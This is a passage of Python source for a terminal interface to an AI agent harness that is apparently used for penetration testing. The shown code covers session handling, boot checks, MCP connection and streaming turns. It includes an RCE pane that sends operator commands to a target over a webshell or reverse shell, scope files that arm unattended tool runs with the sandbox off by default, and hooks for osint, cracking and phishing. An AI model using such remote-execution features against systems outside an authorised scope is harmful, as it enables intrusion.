        """Repaint the session list from the book.

        The marked row is the one *on screen*, not the calling task's session:
        this is called from a worker that may belong to a different session
        than the one it just switched to, and marking the worker's own session
        would light the wrong row.
        """
        try:
            rail = self.query_one("#session-rail", SessionRail)
        except Exception:  # noqa: BLE001 - before compose, or tearing down
            return
        rail.set_sessions(list(self.book), self.book.shown().uid)

    def on_session_rail_selected(self, event) -> None:
        """A row in the session list was clicked."""
        self._switch_session(event.session)

    def _switch_session(self, session) -> None:
        """Make *session* the one on screen. Does not stop anything running.

        Every "which session" question in here is asked of the book's active
        index rather than of ``self.book.current()``. This method is reached
        from a ``@session_work`` worker (``_mount_and_show``), which runs with
        ``CURRENT`` set to the session that *spawned* it — so ``current()``
        would answer the session being left, the guard below would compare the
        target against itself, and the switch would silently do nothing.
        """
        if session is None or session.uid == self.book.shown().uid:
            return
        self.book.activate(session)
        self._show_session(session)
        # The confirmation belongs in the transcript the operator is now
        # looking at, so it is written with CURRENT pointed at the new session.
        with sessions_mod.in_session(session.uid):
            self._sys_line(
                f"session {self.book.position(session)} — {session.label} "
                f"({session.summary()})", ok=True)
        try:
            self.query_one("#input", Input).focus()
        except Exception:  # noqa: BLE001
            pass

    def _copy_selection(self, text: str) -> None:
        """Put *text* on the clipboard. Never fatal — a headless or
        OSC-52-less terminal just keeps the in-app clipboard."""
        text = (text or "").rstrip("\n")
        if not text.strip():
            return
        try:
            self.copy_to_clipboard(text)
        except Exception:
            return
        try:
            bar = self._status_bar()
            n = len(text)
            bar.set_activity(f"copied {n} char{'s' if n != 1 else ''}", busy=False)
            bar.render_bar()
        except Exception:
            pass

    def on_text_selected(self, event: TextSelected) -> None:
        """Mouse-up after a drag across the transcript, rails, or zim-pane."""
        try:
            text = self.screen.get_selected_text()
        except Exception:
            text = None
        if text:
            self._copy_selection(text)

    def on_mouse_up(self, event: MouseUp) -> None:
        """Input has its own selection and does not emit TextSelected.

        Copy whatever is highlighted in the focused input when the mouse
        is released, so the prompt field behaves like the rest of the UI.
        """
        focused = self.focused
        if not isinstance(focused, Input):
            return
        selected = getattr(focused, "selected_text", "") or ""
        if selected:
            self._copy_selection(selected)

    def _boot_checks(self) -> list[tuple[str, str, bool]]:
        cfg = self.cfg
        # The credential question is asked of the *source*, not the environment.
        # `cfg.api_key_present` reads ANTHROPIC_AUTH_TOKEN / ANTHROPIC_API_KEY,
        # which is empty for a session started without the launcher even when
        # a setup command has stored a key — so the boot screen used to
        # report MISSING for a route that was perfectly set up, and "present"
        # for a route whose key the upstream would reject. `credential_state`
        # asks the module that owns the credential, which is the only answer
        # that is true in both cases.
        key, has_credential = sources_mod.credential_state(cfg.base_url)
        base = (cfg.base_url or "").rstrip("/")
        # No route chosen is the fresh state now that DEFAULT_BASE_URL is empty.
        fresh = (key is None and not cfg.api_key_present and not base)
        if fresh:
            has_credential = False
        if has_credential:
            key_line = "present"
        else:
            setup = sources_mod.setup_command(key)
            # The command, not just the word MISSING: the boot screen is the
            # first thing a new operator reads, and it is the one place a
            # "what do I type" answer costs nothing to give.
            if setup:
                key_line = f"MISSING — {setup}"
            elif key is None:
                key_line = "MISSING — /zim-source or /openai-endpoint"
            else:
                key_line = "MISSING"
        checks: list[tuple[str, str, bool]] = [
            ("API KEY", key_line, has_credential),
            ("ENDPOINT", cfg.redacted_endpoint(), True),
            ("MODEL", cfg.display_model, True),
            ("CWD", str(cfg.workdir), True),
        ]
        scope = self.agent.scope
        if scope.armed:
            checks.append((
                "ALLOW.YAML",
                f"{scope.allow.describe()} — session ARMED, tools run unattended",
                True,
            ))
        else:
            checks.append(("ALLOW.YAML", "not loaded — session not armed", True))
        if scope.deny_path is not None:
            checks.append(("OUT-OF-SCOPE", f"{scope.deny.describe()} — blocked", True))
        else:
            checks.append(("OUT-OF-SCOPE", "not loaded — nothing blocked", True))
        # A stale scope.yaml is the one genuinely alarming state: the operator
        # may believe a guard is armed when nothing at all is loaded.
        if cfg.legacy_scope_path is not None:
            checks.append((
                "SCOPE.YAML",
                f"{cfg.legacy_scope_path} ignored — split into allow.yaml / "
                "out-of-scope.yaml; nothing is armed",
                False,
            ))
        checks.append((
            "SANDBOX",
            "UNRESTRICTED (default)" if cfg.unsafe else "enabled (--sandbox)",
            True,
        ))
        checks.append((
            "TOOLS",
            f"{len(tools_mod.TOOL_SCHEMAS)} registered "
            "(bash, io, search, web)",
            True,
        ))
        return checks

    def _boot_done(self, typed: list[str] | None = None, submit: bool = False) -> None:
        self.pop_screen()
        # Apply the palette now, not just on /theme — otherwise the input
        # border and scrollbars keep the default green under --theme amber/cyan.
        self._apply_palette()
        # Seed the status bar so it reflects the configured model from the start.
        bar = self._status_bar()
        bar.model = self.cfg.display_model
        bar.render_bar()
        self.query_one(HeaderBar).set_scope(
            self.agent.scope.badge(),
            self.agent.scope.armed,
        )
        self._splash()
        self._voice_welcome()
        self._discord.start()
        self._discord.set_activity("Idle", self.cfg.display_model)
        # A session relaunched by `/panes` arrives with its conversation already
        # in `agent.messages` and an empty transcript pane — `/load` restores the
        # history but nothing repaints it. Replaying it here is what makes
        # "your session continues there" true rather than a claim the operator
        # has to take on faith.
        self._replay_transcript()
        # A route with no credential is said out loud here, before the operator
        # types anything. The boot screen already flags it, but that scrolls
        # away the moment the first prompt is typed — and the first prompt is
        # exactly the thing that cannot work. Saying it once, with the command,
        # is what turns "it just errors" into "I have one thing to do".
        missing = self.agent.missing_credential()
        if missing:
            self._chat_pane().write_block(R.setup_block(missing, self.palette))
        # The split is a deliberate weakening on upgrade, so it is said out
        # loud in the transcript too — not just the boot checks, which scroll
        # away the moment the first prompt is typed.
        if self.cfg.legacy_scope_path is not None:
            self._sys_line(
                f"{self.cfg.legacy_scope_path} is ignored — the scope guard was "
                "split into allow.yaml (declared targets, arms the session) and "
                "out-of-scope.yaml (never touch). Nothing is armed or blocked.",
                warn=True,
            )
        # Fold any campaigns left in the old `<scope>-<stamp>` layout into one
        # directory per scope. Done at boot, before anything can read the hunts
        # store, so `/summary-hunt` and `/findings` see the merged layout from
        # the first command. Idempotent, and cheap: it walks a directory of
        # directories and moves files only when the old layout is still there.
        try:
            merged = hunt_mod.migrate_hunts(self.cfg)
        except Exception:  # noqa: BLE001
            merged = []
        if merged:
            self._sys_line(
                f"merged {len(merged)} old hunt campaign(s) into one directory "
                f"per scope under {Path(self.cfg.state_dir) / 'hunts'}", ok=True)
        # Then file each campaign's flat `findings/` and `plans/` into the
        # per-wave directories. Runs after the merge, because a legacy campaign
        # has to be inside its scope before it can be reorganised. Also
        # idempotent: a second boot finds no flat directories and does nothing.
        try:
            refiled = hunt_mod.reorganise_waves(self.cfg)
        except Exception:  # noqa: BLE001
            refiled = []
        if refiled:
            self._sys_line(
                f"filed {len(refiled)} hunt artefact(s) into per-wave "
                "directories", ok=True)
        inp = self.query_one("#input", Input)
        # Same reason, for the other local proxy with a public catalog: its
        # model ids are `provider/model`, none of which appear in the declared
        # fallback beyond the free one, so a cold cache would offer a one-entry
        # list until the operator happened to run /iteracompute-models.
        if sources_mod.active_key(self.cfg.base_url) == "iteracompute":
            self._warm_iteracompute_catalog()
        # And again for InfronAI, for the same reason: every id it serves is
        # `provider/model`, and the declared fallback is a snapshot of a free
        # lineup that changes over time.
        elif sources_mod.active_key(self.cfg.base_url) == "infronai":
            self._warm_infronai_catalog()
        # And again for NVIDIA. Its catalog is public and every id is
        # `provider/model`, so a cold cache would offer the five measured ids
        # instead of the ~57 chat entries the endpoint actually lists.
        elif sources_mod.active_key(self.cfg.base_url) == "nvidia":
            self._warm_nvidia_catalog()
        # And InferX's, on the same terms: a cold cache offers the declared
        # fallback, and this is the cheapest read that says whether the key on
        # disk is still accepted — the Models route answers 401 without one.
        elif sources_mod.active_key(self.cfg.base_url) == "inferx":
            self._warm_inferx_catalog()
        # And Inferbase's, which is the one catalog here that carries a window
        # and a price per model — a cold cache would offer the declared
        # free-band list with neither, and /model would print the estimate
        # table's figure for a model the gateway prices for itself.
        elif sources_mod.active_key(self.cfg.base_url) == "inferbase":
            self._warm_inferbase_catalog()
        # And Zro's, whose catalog is public and carries the prices /model
        # prints — a cold cache would show the harness's estimate for models
        # the gateway prices for itself.
        elif sources_mod.active_key(self.cfg.base_url) == "moonmath":
            self._warm_moonmath_catalog()
        elif sources_mod.active_key(self.cfg.base_url) == "coarena":
            self._warm_coarena_catalog()
        # And Packet.ai's, on the same terms: the catalogue is key-gated, so a
        # cold cache offers the declared fallback and this is the cheapest read
        # that says whether the key on disk is still accepted — the Models route
        # answers 403 without one and 401 with a wrong one.
        elif sources_mod.active_key(self.cfg.base_url) == "dashpacket":
            self._warm_dashpacket_catalog()
        # And Nousai's, key-gated on the same terms: a cold cache would
        # otherwise offer only the declared snapshot until /nousai-models is
        # run, and /model needs the live free list immediately after a launch.
        elif sources_mod.active_key(self.cfg.base_url) == "nousai":
            self._warm_nousai_catalog()
        # And PrismRouter's, key-gated on the same terms; a cold cache would
        # otherwise offer only the declared snapshot until /prismrouter-models
        # is run.
        elif sources_mod.active_key(self.cfg.base_url) == "prismrouter":
            self._warm_prismrouter_catalog()
        # Connect any configured MCP servers. Off the UI thread: a stdio server
        # is a child process that has to start and answer a handshake, and a
        # slow one must not hold up the prompt. The tools join the tool set as
        # soon as the connection lands, so a turn started before then simply
        # does not see them — which is the right failure, not a broken one.
        self._connect_mcp_async()
        # Replay anything the user typed while the boot animation was running.
        text = "".join(typed or [])
        inp.focus()
        self.set_interval(1.0, self._tick_status)
        self.set_interval(self.SPIN_TICK, self._tick_spin)
        self.set_interval(0.55, self._flash_cursor)
        self.set_interval(0.25, self._tick_rails)
        self._sync_rails()
        if text and submit:
            # Enter arrived during boot: deliver the whole buffered line now.
            self.call_after_refresh(self._submit_text, text)
        elif text:
            inp.value = text
            inp.cursor_position = len(inp.value)

    def _connect_mcp_async(self) -> None:
        """Connect configured MCP servers without blocking the prompt.

        A stdio server is a child process: it has to start, answer
        ``initialize`` and list its tools, and any of those can be slow or hang.
        Doing it on the UI thread would freeze the interface before the operator
        has typed anything, so it runs on a worker and the result is reported
        when it lands.

        A failure is reported once, quietly, and does not stop the session: one
        broken entry in ``mcp.json`` must not cost the operator every working
        server, and it must not stop them using the harness.
        """
        try:
            servers = mcp_mod.load_config()
        except mcp_mod.MCPError as e:
            self._sys_line(str(e), warn=True)
            return
        if not servers:
            return

        def _work() -> None:
            reg = mcp_mod.registry()
            reg.connect_all(servers)
            self.call_from_thread(self._mcp_connected, servers)

        threading.Thread(target=_work, daemon=True).start()

    def _mcp_connected(self, servers) -> None:
        """Report what the background connect found."""
        reg = mcp_mod.registry()
        total = len(reg.tools())
        for cfg in servers:
            if not cfg.enabled:
                continue
            if cfg.name in reg.errors:
                self._sys_line(f"mcp {cfg.name}: {reg.errors[cfg.name]}", warn=True)
        if total:
            names = ", ".join(sorted(reg.clients))
            self._sys_line(
                f"{total} MCP tool(s) from {names} — /mcp tools to see them",
                ok=True)

    def _replay_transcript(self) -> None:
        """Redraw a restored conversation in the transcript pane.

        Only fires when the agent already holds history at boot — which is the
        `/panes` relaunch, since a normal launch starts empty. The renderers are
        the same ones a live turn uses, so a replayed answer looks like the
        answer did.
        """
        from .. import panes as _panes

        pairs = _panes.transcript_of(self.agent.messages)
        if not pairs:
            return
        p = self.palette
        chat = self._chat_pane()
        chat.write_block(
            R.warning_block(
                f"resumed — {len(pairs)} message(s) from before the relaunch",
                p,
            )
        )
        for role, text in pairs:
            if role == "user":
                chat.write_block(R.user_prompt_block(text, p))
            else:
                chat.write_block(markdown_renderable(text, p))

    def _submit_text(self, text: str) -> None:
        text = text.strip()
        if not text:
            return
        if text.startswith("/"):
            self._handle_command(text)
        else:
            self._run_turn(self._expand_at_refs(text))

    def _expand_at_refs(self, text: str) -> str:
        """Turn ``@path`` mentions into an attached-files block for the model.

        The visible prompt keeps the short form; the model receives the file
        contents inline so a mention is immediately actionable.
        """
        import re

        from ..sandbox import SandboxError, resolve_in_jail

        tokens = re.findall(r"(?<!\w)@([^\s@]+)", text)
        if not tokens:
            return text
        attached: list[str] = []
        for tok in dict.fromkeys(tokens):  # de-dupe, keep order
            raw = tok.rstrip(".,;:)")
            try:
                path = resolve_in_jail(self.cfg.workdir, raw, self.cfg.unsafe, must_exist=True)
            except SandboxError:
                continue
            if path.is_dir():
                try:
                    listing = "\n".join(
                        sorted(p.name + ("/" if p.is_dir() else "") for p in path.iterdir())
                    )
                except Exception:
                    listing = "(unreadable)"
                attached.append(f"--- {raw}/ (directory) ---\n{listing}")
                continue
            try:
                body = path.read_text(errors="replace")
            except Exception:
                continue
            limit = self.cfg.max_output_chars
            if len(body) > limit:
                body = body[:limit] + f"\n... [truncated at {limit} chars] ..."
            attached.append(f"--- {raw} ---\n{body}")
        if not attached:
            return text
        return text + "\n\n[referenced files]\n" + "\n\n".join(attached)

    def _splash(self) -> None:
        """The banner, centred, at whatever width the transcript has now.

        Written as one renderable and centred by ``Align`` rather than padded
        into place by hand. The transcript reflows every block it holds when a
        rail is dragged (see ``RainRichLog._reflow``), so a banner centred in
        the string would be correct at launch and off-centre from the first
        resize onward; an ``Align`` re-centres on every re-render because the
        renderable is kept, not the rendered lines.
        """
        from rich.align import Align
        from .banner import splash_mark

        mark = splash_mark(self.palette, model=self.cfg.display_model,
                           base_url=self.cfg.base_url)
        self._chat_pane().write_block(Align.center(mark))

    # ---- timers -----------------------------------------------------------
    # The timers walk *every* session, not just the one on screen. A background
    # turn is still a turn: its wheel has to keep turning, its waveform has to
    # keep sampling and its loop node has to keep breathing, or switching to it
    # mid-run would show a frozen bar and a flat graph for work that is very
    # much alive. Each session's widgets are its own, so this is a loop over
    # the book rather than a second timer per session.
    def _tick_status(self) -> None:
        for session in self.book:
            bar = session.bar
            if bar is not None:
                bar.render_bar()
            self._sample_throughput(session)

    def _tick_spin(self) -> None:
        """Advance the busy wheel one frame. Idle ticks do no work at all.

        A turn with no tokens arriving has nothing else repainting the bar, so
        without this the only thing on screen is a still line and the words
        changing every few seconds — which is what "frozen" looks like even
        when the request is healthy.
        """
        for session in self.book:
            bar = session.bar
            if bar is not None:
                bar.tick_spin()

    def _sample_throughput(self, session=None) -> None:
        """Feed a session's waveform a tokens-per-second sample.

        Sampled on the existing 1s status tick rather than a timer of its own:
        the delta over one second *is* the rate, so a second timer would only
        measure the same thing more often.
        """
        session = session or self._sess
        agent = session.agent
        if agent is None:
            return
        now = agent.session_output_tokens
        delta = max(0, now - session.last_output_tokens)
        session.last_output_tokens = now
        if not session.busy:
            return
        try:
            if session.tele is not None:
                session.tele.push_wave(float(delta))
        except Exception:
            pass

    # ---- rails ------------------------------------------------------------
    def _tick_rails(self) -> None:
        """0.25s heartbeat: the loop node breathes, the live card's clock runs."""
        for session in self.book:
            if session.loop is not None:
                try:
                    session.loop.tick_pulse()
                except Exception:  # noqa: BLE001 - a rail tick must not raise
                    pass
            if session.chat is not None:
                try:
                    session.chat.card_tick()
                except Exception:  # noqa: BLE001
                    pass
        self._drain_phish()

    def _sync_rails(self) -> None:
        """Push the agent's session totals into the rails.

        Called at boot and after every turn — anywhere the numbers change
        without an event to carry them. Pushes the *calling task's* session, so
        a background turn updates its own rail rather than the one on screen.
        """
        rail = self._telemetry_rail()
        loop = self._loop_rail()
        if rail is None and loop is None:
            return
        a = self.agent
        if a is None:
            return
        if rail is not None:
            rail.set_cost(a.session_cost, a.session_input_tokens,
                          a.session_output_tokens)
            window = a.context_window()
            rail.set_context(self._last_call_input, window,
                             a.compact_threshold(window))
        if loop is not None:
            bar = self._status_bar()
            loop.set_counters(a.turn_count, bar.iterations if bar else 0)

    def on_button_pressed(self, event) -> None:
        if getattr(getattr(event, "button", None), "id", "") == "focus-toggle":
            self._toggle_focus()
            event.stop()

    def on_rce_pane_submitted(self, event: RCEPane.Submitted) -> None:
        """The operator pressed enter in the RCE pane — run it on the target.

        The manager is blocking (urllib for a webshell, a socket for a reverse
        shell), so this goes on a worker thread and the journal comes back
        through the subscription the pane already has. Nothing is painted here.
        """
        command = (event.command or "").strip()
        if not command:
            return
        manager = self._rce_manager()
        if manager is None:
            return
        if not manager.current:
            self._sys_line("rce: no session — connect a webshell or start a "
                           "listener first", warn=True)
            return
        self._rce_attach_subscription()
        self._rce_run_operator_command(command)

    @session_work(exclusive=False, thread=True)
    def _rce_run_operator_command(self, command: str) -> None:
        """Execute an operator command off the UI thread."""
        manager = self._rce_manager()
        if manager is None:
            return
        try:
            manager.execute(self.cfg, command, source="operator")
        except Exception as e:  # noqa: BLE001 - a failed command must not kill the pane
            self.call_from_thread(
                self._sys_line, f"rce: {e}", True)

    def _toggle_focus(self) -> None:
        """Hide both side rails, or bring them back; the middle keeps its width."""
        screen = self.screen
        on = not screen.has_class("focus-mode")
        if on:
            screen.add_class("focus-mode")
        else:
            screen.remove_class("focus-mode")
        try:
            self.query_one(HeaderBar).set_focus_mode(on)
        except Exception:  # noqa: BLE001
            pass
        self._sys_line("focus mode — rails hidden" if on
                       else "focus mode off — rails restored", ok=True)

    def on_resize(self, event) -> None:
        """Drop the rails on a narrow terminal rather than squeezing the chat."""
        screen = self.screen
        if screen is None:
            return
        if event.size.width < 100:
            screen.add_class("narrow")
        else:
            screen.remove_class("narrow")

    def _flash_cursor(self) -> None:
        """Blink the live cursor in every session that is streaming.

        Every session, not just the visible one: a background turn's cursor is
        what tells the operator, when they switch to it, that it is still
        arriving rather than stuck.
        """
        for session in self.book:
            if not session.busy or session.chat is None:
                continue
            try:
                session.chat.flash_cursor()
                if session.stream_buf:
                    session.chat.set_stream(session.stream_buf)
                if session.reason_buf:
                    session.chat.set_reasoning(session.reason_buf)
            except Exception:  # noqa: BLE001 - a paint tick must not raise
                pass

    async def _verb_spinner(self) -> None:
        """Rotate the hacker verb while the wheel turns at ``SPIN_TICK``.

        The words change slowly on purpose. They used to step every 0.35s,
        which read as text flicker rather than motion — and with nothing else
        moving, a silent turn looked like a still screen. The wheel is the
        animation now; this only renames what it is doing, at a pace a person
        can read.
        """
        bar = self._status_bar()
        i = 0
        while self.busy:
            # A concrete activity ("bash grep …", "switching to X") is more
            # useful than a mood word, and it is the only thing on screen while
            # that tool runs — so the verb only renames a thinking state, never
            # a running one. The wheel keeps turning either way; it is on its
            # own tick, not this loop's.
            thinking = bar is None or bar.activity in THINKING_VERBS or \
                bar.activity in ("thinking", "")
            if bar is not None and not bar.hold and thinking:
                bar.activity = THINKING_VERBS[i % len(THINKING_VERBS)]
                bar.render_bar()
            i += 1
            await asyncio.sleep(self.VERB_SECONDS)

    # ---- busy spinner -------------------------------------------------------
    #: One wheel step every 0.08s — 12.5fps, the cadence the reference TUI's
    #: spinner runs at. Fast enough to read as rotation, and repainting one line
    #: of text at that rate costs nothing beside the stream it accompanies.
    SPIN_TICK = 0.08
    #: How long one hacker verb stays up. Far slower than the wheel: the motion
    #: carries "still working"; the word only colours it. At 0.35s the two were
    #: fighting, and the bar read as flickering text rather than a spinner.
    VERB_SECONDS = 2.4

    # ---- compaction animation ---------------------------------------------
    #: Frames per second for the compaction panel and the rail sweep. 0.09s is
    #: fast enough to read as motion (11fps of a 4-row cascade) and slow enough
    #: that repainting two widgets cannot cost a frame of the stream.
    COMPACT_TICK = 0.09

    def _start_compact_animation(self) -> None:
        """Start the fast repaint loop for a compaction, if it is not running."""
        if getattr(self, "_compact_timer", None) is not None:
            return
        self._compact_timer = self.set_interval(
            self.COMPACT_TICK, self._compact_frame_tick)

    def _stop_compact_animation(self) -> None:
        timer = getattr(self, "_compact_timer", None)
        if timer is not None:
            try:
                timer.stop()
            except Exception:  # noqa: BLE001 - a stopped timer is already fine
                pass
        self._compact_timer = None

    def _compact_frame_tick(self) -> None:
        """One frame of the compaction animation: panel, rail sweep, status.

        Walks every session for the same reason the other timers do — a
        compaction in a background session is still a compaction, and its panel
        has to be finished by the time the operator switches to it. The timer
        stops when *no* session has one running.
        """
        alive = False
        for session in self.book:
            chat = session.chat
            if chat is None:
                continue
            try:
                if chat.compact_active:
                    alive = chat.compact_tick() or alive
                if session.tele is not None:
                    session.tele.tick_context()
                if session.bar is not None:
                    session.bar.tick_compaction()
            except Exception:  # noqa: BLE001 - shutting down
                continue
        if not alive:
            # Every panel has closed (or never opened): nothing left to paint,
            # so the timer stops itself rather than spinning for the session.
            self._stop_compact_animation()

    # ---- input ------------------------------------------------------------
    def _completer(self) -> CompletionPopup:
        return self.query_one("#complete", CompletionPopup)

    def _visible_completions(self) -> bool:
        try:
            return self._completer().has_class("visible")
        except Exception:
            return False

    @on(Input.Changed, "#input")
    def _on_input_changed(self, event: Input.Changed) -> None:
        try:
            # The caret, not the end of the line: a mention edited mid-prompt
            # has to be the one the popup is describing.
            self._completer().refresh_for(
                event.value, self.cfg.workdir, event.input.cursor_position)
        except Exception:
            pass

    def on_key(self, event) -> None:
        """Route completion keys before the Input sees them."""
        if not self._visible_completions():
            return
        comp = self._completer()
        key = event.key
        if key == "down":
            comp.move(1)
            event.stop(); event.prevent_default()
        elif key == "up":
            comp.move(-1)
            event.stop(); event.prevent_default()
        elif key in ("tab", "enter", "return"):
            inp = self.query_one("#input", Input)
            new = comp.accept(inp.value, inp.cursor_position)
            if new is not None:
                inp.value = new
                inp.cursor_position = len(new)
            comp.remove_class("visible")
            if key == "tab":
                event.stop(); event.prevent_default()
            # Enter with no completion left should submit, so let it through.
        elif key == "escape":
            comp.remove_class("visible")
            event.stop(); event.prevent_default()

    @on(Input.Submitted, "#input")
    def _on_submit(self, event: Input.Submitted) -> None:
        text = event.value.strip()
        self.query_one("#input", Input).value = ""
        self._completer().remove_class("visible")
        if not text:
            return
        # A slash command is dispatched *before* the busy check, because some
        # commands have to work while a run is in flight — `/stop-hunt` and
        # `/summary-hunt` are useless otherwise, and a hunt that cannot be
        # stopped from the prompt is a hunt you can only kill with Ctrl+C.
        # _handle_command decides which commands those are; everything else
        # still refuses when busy.
        if text.startswith("/"):
            self._handle_command(text)
            return
        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return
        self._run_turn(self._expand_at_refs(text))

    # ---- turn worker ------------------------------------------------------
    @session_work(exclusive=True)
    async def _run_turn(
        self,
        text: str,
        display: str | None = None,
        osint_case: Path | None = None,
        finalise: "Callable[[], None] | None" = None,
        deliverable: "Deliverable | None" = None,
        image_paths: list[str] | None = None,
    ) -> None:
        p = self.palette
        chat = self._chat_pane()
        bar = self._status_bar()
        if chat is None or bar is None:
            # The session was closed while this turn was being scheduled. There
            # is no transcript to write to and no bar to drive, so the turn is
            # dropped rather than raising out of a worker.
            return

        self.busy = True
        self._cancelled = False
        self._stream_buf = ""
        self._reason_buf = ""
        self._voice_facts = {"tools": [], "files": []}
        self._voice_error = ""
        self._turn_started = time.monotonic()
        # Cleared per turn: a stale turn_end from the previous one would let
        # `_record_usage` bank an estimate that belongs to a turn already
        # recorded.
        self._last_turn_end = None
        self._usage_before = (self.agent.session_input_tokens,
                              self.agent.session_output_tokens,
                              self.agent.session_cost,
                              self.agent.turn_count)
        self._usage_source = sources_mod.active_key(self.cfg.base_url) or "custom"
        if self.memory.learn(text, source="conversation"):
            self.agent.memory_note = self.memory.prompt_note()
        self._discord.set_activity("Thinking", self.cfg.display_model)
        self._set_rain(False)  # keep the transcript readable during a turn

        loop = self._loop_rail()
        if loop is not None:
            # A previous turn's cap must not carry into this one, or the rail
            # would say CAPPED while the new turn is running fine.
            loop.clear_cap()
            loop.set_stage("thinking")
            loop.set_counters(self.agent.turn_count + 1, 0)

        # The spine joint that opens the turn, then the prompt it belongs to.
        # `display` lets a caller show a short label for a long synthetic prompt
        # (/osint's playbook is thousands of words) while the agent still
        # receives the full text — the transcript shows what the operator
        # typed, not the briefing behind it.
        chat.write_block(R.turn_marker(self.agent.turn_count + 1, p))
        chat.write_block(R.user_prompt_block(display or text, p))
        bar.set_activity("thinking", busy=True)
        spinner = asyncio.create_task(self._verb_spinner())

        try:
            async for ev in self.agent.run_turn(
                    text, deliverable=deliverable, image_paths=image_paths):
                if self._cancelled:
                    break
                await self._handle_event(ev)
        except asyncio.CancelledError:
            raise
        except Exception as e:  # noqa: BLE001
            chat.write_block(R.error_block(f"{type(e).__name__}: {e}", p))
        finally:
            self.busy = False
            spinner.cancel()
            chat.clear_stream()
            # Before card_finish and the buffer reset: a turn can end on
            # reasoning that never got an answer after it — an interrupted
            # turn, or a model that thought and then stopped. Committing here
            # is what keeps that thinking rather than dropping it silently
            # when the slot is torn down.
            self._flush_reasoning(chat, p)
            chat.card_finish()
            self._stream_buf = ""
            bar.set_activity("idle", busy=False)
            bar.input_tokens = self.agent.session_input_tokens
            bar.output_tokens = self.agent.session_output_tokens
            bar.cost = self.agent.session_cost
            bar.turns = self.agent.turn_count
            bar.model = self.cfg.display_model
            bar.render_bar()
            self._record_usage(getattr(self, "_last_turn_end", None))
            loop = self._loop_rail()
            if loop is not None:
                loop.set_stage("idle")
                loop.set_counters(self.agent.turn_count, bar.iterations)
            self._sync_rails()
            self._set_rain(self.rain_on and not any(
                other.busy for other in self.book))
            self._voice_recap(cancelled=self._cancelled)
            self._discord.set_activity("Idle", self.cfg.display_model)
            if self._cancelled:
                self.agent.cancel_turn()
                self._sys_line("turn interrupted", warn=True)
            # An osint run leaves its whole case directory behind — clones,
            # raw API dumps, avatars. Once the report is written, archive it
            # and delete the rest, so ~/.zimzilla does not grow without bound.
            # Runs in the finally block, so an interrupted run is tidied too.
            # finalise_case deletes NOTHING unless it found a report, so a run
            # that failed or was cut short keeps its evidence for inspection.
            #
            # `finalise` is the general form of the same hook: a command whose
            # run leaves state behind hands its own tidy-up callable here rather
            # than each getting its own parameter. `/crack` archives its report
            # but keeps its case (the potfile is worth keeping), which is a
            # different policy from osint's — so the policy lives in the
            # callable, and this block stays ignorant of it.
            if finalise is not None:
                finalise()
            elif osint_case is not None:
                self._finalise_osint(osint_case)
            self.query_one("#input", Input).focus()

    async def _handle_event(self, ev: dict) -> None:
        p = self.palette
        chat = self._chat_pane()
        bar = self._status_bar()
        loop = self._loop_rail()
        tele = self._telemetry_rail()
        if chat is None or bar is None:
            # The session was closed mid-turn. Its widgets are gone, so there
            # is nothing to paint — the turn unwinds on the next event.
            return
        etype = ev["type"]

        if etype == "thinking":
            bar.iterations = ev["iteration"] + 1
            bar.turns = self.agent.turn_count
            bar.set_activity("thinking", busy=True)
            if loop is not None:
                loop.set_stage("thinking")
                loop.set_counters(self.agent.turn_count, bar.iterations)

        elif etype == "reasoning_delta":
            # The model's own thinking, streamed before it answers. Only some
            # endpoints send this — see `_stream_once` in agent.py for which,
            # and why an endpoint that drops it changes nothing here.
            self._reason_buf += ev["text"]
            if self.cfg.show_thinking:
                chat.set_reasoning(self._reason_buf)

        elif etype == "text_delta":
            # The first character of the answer means the thinking that
            # produced it is finished, so commit it now. Doing it here rather
            # than at turn_end is what keeps the transcript in the order the
            # two actually arrived in, and stops the live slot being cleared
            # out from under a half-read block when the answer takes over.
            if not self._stream_buf and self._reason_buf:
                self._flush_reasoning(chat, p)
            self._stream_buf += ev["text"]
            chat.set_stream(self._stream_buf)

        elif etype == "retry":
            self._flush_stream(chat, p)
            self._sys_line(
                f"transport error ({ev['reason']}) — retry {ev['attempt']}/{ev['max']} "
                f"in {ev['delay']:.1f}s",
                warn=True,
            )
            bar.set_activity(f"retry {ev['attempt']}/{ev['max']}", busy=True)

        elif etype == "thinking_adaptive":
            # The endpoint refused the budget shape and named the adaptive one.
            # Worth a line: the effort setting is still in force, but it is now
            # carried by `output_config.effort` rather than a token budget, and
            # an operator who set /effort high should know which knob is live.
            self._flush_stream(chat, p)
            self._sys_line(
                "this model uses adaptive thinking — switched from a token "
                "budget to output_config.effort, retrying",
                warn=True,
            )

        elif etype == "param_dropped":
            # The model refused a sampling knob the harness sent; it is dropped
            # and the request retried. Worth one dim line — otherwise the
            # session silently stops honouring a setting the operator chose,
            # and the next turn looks like it ignored them.
            self._flush_stream(chat, p)
            self._sys_line(
                f"this model does not accept `{ev['param']}` — dropped for this "
                f"session and retrying",
                warn=True,
            )

        elif etype == "images_dropped":
            # The route refused the screenshot — either it is text-only, or its
            # image path is down. The tool's text is still worth having, so the
            # turn carries on and this says exactly what was lost rather than
            # showing a bare 400 or a 503 the operator cannot act on.
            self._flush_stream(chat, p)
            n = ev.get("count") or 0
            self._sys_line(
                f"this route cannot see images — {n} attachment"
                f"{'s' if n != 1 else ''} dropped; continuing with the page "
                "text. Switch to a vision-capable model to see the screen.",
                warn=True,
            )

        elif etype == "usage":
            # The agent has not yet folded this turn's usage into its session
            # totals, so add it here for a live running figure. Any team
            # workers' usage rides on top — they spent against the same session
            # and dropping them here would make the total jump backwards when
            # the synthesis turn starts.
            team_in, team_out, team_cost = self._team_tokens
            bar.input_tokens = self.agent.session_input_tokens + team_in + ev["input"]
            bar.output_tokens = self.agent.session_output_tokens + team_out + ev["output"]
            bar.cost = self.agent.session_cost + team_cost + ev["cost"]
            bar.render_bar()
            # ev["input"] is this one call's prompt size — the closest thing to
            # a live context reading available. On a route that reports no
            # usage it is 0, so the agent sends the estimate alongside as
            # ``context``: the gauge must show the prompt growing even where
            # nothing is billed, or it would read 0% right up to the compaction.
            self._last_call_input = ev.get("context") or ev["input"]
            if tele is not None:
                # The window is passed alongside so the gauge's percentage is a
                # share of *this model's* window, not of the configured
                # fallback — resolved the same way the auto-compact threshold
                # resolves it, so the two can never disagree. The threshold is
                # that same resolution, drawn as a marker on the bar.
                window = self.agent.context_window()
                tele.set_context(self._last_call_input, window,
                                 self.agent.compact_threshold(window))

        elif etype == "tool_call":
            self._flush_stream(chat, p)
            args = ev["args"] or {}
            # The live card: one slot, transitioning requested → running. It is
            # only *visible* for a slow tool — an instant read finishes before
            # the next paint, which is the correct behaviour, not a bug.
